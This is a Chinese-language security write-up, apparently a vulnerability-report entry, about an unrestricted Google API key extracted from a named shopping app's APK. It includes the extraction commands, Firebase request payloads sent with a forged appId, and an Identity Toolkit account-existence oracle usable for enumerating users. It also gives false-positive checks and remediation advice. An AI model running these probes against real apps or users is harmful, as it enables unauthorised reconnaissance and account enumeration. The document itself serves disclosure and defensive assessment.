# APK 内置 Google API Key 未配置「Android 应用」限制 → 匿名调用 Firebase 客户端面

> 本文 key / appId / fcm sender 等已脱敏。复现时按第 2 节从目标 APK 现场提取，不要向本文找原值。
> 通用形态与数据面判读框架见知识库条目 `google-api-key-unrestricted-anon-firebase-installation-ident`（id 9871）；
> 本条是产品实例，补充 Identity Toolkit 账号存在性 oracle、Storage 412 判据与 40hex 假指纹排除法。

## 0. 一句话

Android APK 的 `resources.arsc` 内置 Google API Key（Firebase 客户端凭据），该 key **未配置「Android 应用」限制**：
请求不带 `X-Android-Package` / `X-Android-Cert`、`appId` 用全 0 伪造值，仍被 Google 侧接受，
可匿名调用 Remote Config 与 Identity Toolkit。数据面（RTDB / Firestore / Storage / Hosting）实测全关，
**只证明客户端凭据可被任意第三方滥用，未取得用户数据** → low。

## 1. 前置

- 目标官网提供公开 APK 下载（本例：站内 `/app/download` 页给出 CDN 直链）
- 能直连 `*.googleapis.com`；平台记录代理对该域可能 TLS EOF，此时 `curl --noproxy '*'`
- 无需任何账号、Cookie、OAuth、设备

## 2. 从 APK 取配置（零账号、零成本）

```bash
curl -sS -o app.apk 'https://<cdn-host>/app/apk/<APP>_RELEASE_V<ver>.apk'
unzip -p app.apk resources.arsc | strings -n 8 | grep -E 'AIza|firebaseio|appspot|seagm-app'
# 或直接扫整包
python3 -c "import re;print(sorted(set(re.findall(rb'AIza[0-9A-Za-z_-]{35}',open('app.apk','rb').read()))))"
```

本例取值（已脱敏）：

| 字段 | 值 |
|---|---|
| `google_api_key` / `google_crash_reporting_api_key` | `AIzaSy...<REDACTED>`（39 字符） |
| `google_app_id` | `1:515891214215:android:<HEX20>` |
| `project_id` | `seagm-app` |
| `project_number` | `515891214215` |
| `google_storage_bucket` | `seagm-app.appspot.com` |
| `firebase_database_url` | `https://seagm-app.firebaseio.com` |
| 包名 / 版本 | `com.seagm.store` / v3.7.42 (VersionCode 3742) |

`resources.arsc` 里的 `com.google.firebase.crashlytics.build_ids_build_id` 数组项是 **native 库的 GNU Build ID**
（`readelf -n lib/x86_64/*.so` 的 `Build ID` 与之逐字节相同），**不是**签名证书 SHA-1、也不是 API secret。
误把它当泄露凭据上报是最常见的假阳性。

## 3. 形态判定：一发定性（核心证据）

```http
POST https://firebaseremoteconfig.googleapis.com/v1/projects/515891214215/namespaces/firebase:fetch?key=<KEY>
Content-Type: application/json

{"appInstanceId":"probe-7f3a9c11","appId":"1:515891214215:android:0000000000000000"}
```

```http
HTTP 200
{"state": "NO_TEMPLATE"}
```

两条硬判据：
1. **不带任何 `X-Android-Package` / `X-Android-Cert` 仍 200** → key 没配「Android 应用」限制；
2. **`appId` 全 0 仍被接受** → 服务端不校验 appId 归属，任何人可用任意 appId 打到该项目。

> `NO_TEMPLATE` 是**成功**，不是失败：它证明 key 有效、未受限、能打到项目上；项目只是没下发模板。

### 3.1 阴性对照（必做，排除缓存/误报）

```http
POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=AIzaSy<随机35字符>  → 400 {"message":"API key not valid. Please pass a valid API key."}
POST .../v1/projects/111111111111/namespaces/firebase:fetch?key=<真KEY> → 404 {"message":"[NOT_FOUND]: Project identifier look-up failed for project name [projects/111111111111]"}
```

第二发证明响应是**项目相关**的，不是代理页/缓存造出来的 200。

## 4. 影响面探针（逐面记录，决定 low/medium/high）

| 面 | 请求 | 实测返回 | 判读 |
|---|---|---|---|
| Identity Toolkit 匿名注册 | `POST /v1/accounts:signUp?key=<KEY>` `{"returnSecureToken":true}` | `400 ADMIN_ONLY_OPERATION` | 匿名注册关闭 |
| Identity Toolkit 密码登录 | `POST /v1/accounts:signInWithPassword?key=<KEY>` 随机邮箱 | `400 PASSWORD_LOGIN_DISABLED` | 密码登录关闭 |
| Identity Toolkit 账号存在性 | `POST /v1/accounts:createAuthUri?key=<KEY>` `{"identifier":"<邮箱>","continueUri":"http://x/"}` | `200 {"registered": false}` | **存在性 oracle**：registered 字段区分账号，可批量枚举注册状态 |
| Identity Toolkit 重置邮件 | `POST /v1/accounts:sendOobCode?key=<KEY>` PASSWORD_RESET + 随机邮箱 | `400 EMAIL_NOT_FOUND` | 同上，另一条 oracle 路径（`EMAIL_NOT_FOUND` vs 200） |
| RTDB | `GET https://seagm-app.firebaseio.com/.json?shallow=true` | `423 {"error":"The Firebase database 'seagm-app' has been deactivated."}` | 库已停用 |
| Firestore | `GET /v1/projects/seagm-app/databases/(default)/documents?key=<KEY>` | `404`；ListDatabases `401 API keys are not supported` | 服务未启用 / 协议层不收 API key |
| Firebase Storage | `GET https://firebasestorage.googleapis.com/v0/b/seagm-app.appspot.com/o?maxResults=5&key=<KEY>` | `412 "A required service account is missing necessary permissions..."` | 桶存在但服务账号未正确链接，不可列举（≠ 404 桶不存在） |
| GCS | `GET storage/v1/b/<bucket>/o?key=<KEY>` | `401 blocked` | API 限制白名单外 |
| Hosting | `GET https://seagm-app.web.app/` / `.firebaseapp.com` | `404 Site Not Found` | 无站点 |
| FCM v1 | `POST fcm.googleapis.com/v1/projects/515891214215/messages:send?key=<KEY>` | `401 API keys are not supported by this API` | 协议层拒绝，非 key 失效 |
| Dynamic Links | `POST firebasedynamiclinks.googleapis.com/v1/shortLinks?key=<KEY>` 空 body | `400 DYNAMICLINK_NOT_SET` | key 被接受，未实际建链 |
| 旁证：白名单生效 | `youtube/v3` → 403 Permission denied；`maps geocode` → "This API is not activated on your API project" | — | key 的 API 限制白名单确实存在（只管服务，不管来源应用） |

## 5. 成立判据 / 失败原因

**成立（同时满足）**
1. 从**官方公开 APK** 取到 key 与 project number（不是从第三方泄露库抄的）；
2. 不带 `X-Android-*` 头 + 全 0 `appId` 打 Remote Config 得 200；
3. 随机伪 key 得 `API key not valid`、错误 project number 得 `NOT_FOUND`（证明响应与项目绑定）。

**常见失败/误判**
- 把 `NO_TEMPLATE` 当 key 无效 → 错，200 就是结论；
- 把 `412 service account missing`（桶存在）与 `404`（桶不存在）混为一谈；
- 把 ARSC 里的 40hex build id 当签名 SHA-1 或 API secret；
- 把 FCM `401 API keys are not supported` 当 key 被禁；
- 代理中间人造成假 200/假 404：`curl --noproxy '*'`、`requests trust_env=False`，并核对响应里的项目号；
- 为验证而真的 `signUp` / 批量 `sendOobCode`：前者会写入用户池，后者可能触发配额与风控，只用只读面 + 极少量 oracle 探测。

## 6. 报告口径

- 可证明：APK 内置的 Google API Key 未做「Android 应用」限制，任意第三方零凭据可调用该项目 Firebase 客户端服务
  （Remote Config、Identity Toolkit），并据 Identity Toolkit 响应做账号注册状态判断（存在性 oracle）。
- 不可证明：读取用户数据、接管账号、后台/服务器权限（本条四个数据面全阴性，须写进报告）。
- 定级：low（公开客户端标识 + 无数据面；若有 Oracle 级枚举需求可提至 medium）。
- 修复：GCP Console 给该 key 补「Android 应用限制」（包名 + 签名 SHA-1），并把「API 限制」白名单收紧到实际调用的 API；
  敏感配置改服务端下发；如已暴露历史配置，轮换 key。

## 7. 溯源

2026-11-18 UTC，ARTEX 执行机：APK 静态解析（python3 ARSC parser + `readelf -n`）+ curl `--noproxy '*'` 直连 Google API
（平台记录代理对该域 TLS EOF）。APK 从目标官网 `/app/download` 页面的 CDN 直链下载。